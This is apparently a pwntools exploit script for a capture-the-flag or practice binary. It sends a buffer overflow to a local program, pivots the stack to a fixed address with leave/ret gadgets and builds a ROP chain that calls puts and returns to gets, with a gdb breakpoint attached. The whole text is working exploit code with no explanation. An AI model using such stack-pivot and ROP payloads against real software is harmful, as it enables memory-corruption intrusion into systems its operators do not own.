from pwn import *

context.terminal = "tmux splitw -h".split()
context.binary = elf = ELF("./a.out")

p = elf.process()
gdb.attach(p, gdbscript="""
    b *main+110
""")

buff = 0x404c00
pop_rbp = 0x000000000040117d
ret = 0x000000000040101a
leave_ret = 0x00000000004011d4
lea_gets = 0x00000000004011a2

payload = cyclic(0x20) + p64(buff) + p64(lea_gets)
p.sendline(payload)

payload = cyclic(0x20) + p64(buff+0x18) + p64(ret) + p64(elf.sym.puts) + p64(pop_rbp) + p64(buff-0xe0) + p64(ret) * 10 + p64(lea_gets)
p.sendline(payload)
p.interactive()